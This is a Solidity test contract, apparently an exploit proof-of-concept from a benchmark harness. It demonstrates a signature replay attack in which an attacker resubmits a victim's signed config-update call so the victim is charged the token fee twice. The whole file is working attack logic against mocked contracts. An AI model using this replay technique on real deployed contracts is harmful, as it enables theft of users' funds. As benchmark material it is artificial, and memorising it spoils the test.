// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_112_L01_r2 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    string private constant PROPOSAL = "proposal";
    string private constant SERVER = "app.crestal.network";
    string private constant CONFIG = "config-v1";

    address private alice;
    address private bob;
    address private feeWallet;
    bytes32 private myPid;
    bytes32 private myRequestID;
    bytes private sig;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        feeWallet = blueprint.feeCollectionWalletAddress();

        mockToken.mint(alice, 1000e18);

        _victim(alice);
        _attacker(bob);

        _setup();
        _createAgent();
        _signUpdate();
        _firstUpdateAndReplay();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent() private {
        myPid = keccak256(abi.encodePacked("project"));
        vm.prank(alice);
        myRequestID = blueprint.createAgentWithToken(
            myPid, PROPOSAL, workerAddress, SERVER, address(mockToken)
        );
    }

    function _signUpdate() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(myPid, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _firstUpdateAndReplay() private {
        uint256 aliceBefore = mockToken.balanceOf(alice);
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), myPid, myRequestID, CONFIG, sig
        );
        uint256 aliceAfterFirst = mockToken.balanceOf(alice);
        assertEq(aliceBefore - aliceAfterFirst, COST, "first update should charge");

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), myPid, myRequestID, CONFIG, sig
        );

        uint256 aliceAfterReplay = mockToken.balanceOf(alice);
        uint256 feeAfterReplay = mockToken.balanceOf(feeWallet);

        assertEq(aliceAfterFirst - aliceAfterReplay, COST, "replay should charge victim again");
        assertEq(feeAfterReplay - feeBefore, 2 * COST, "fee wallet should receive twice");
    }
}
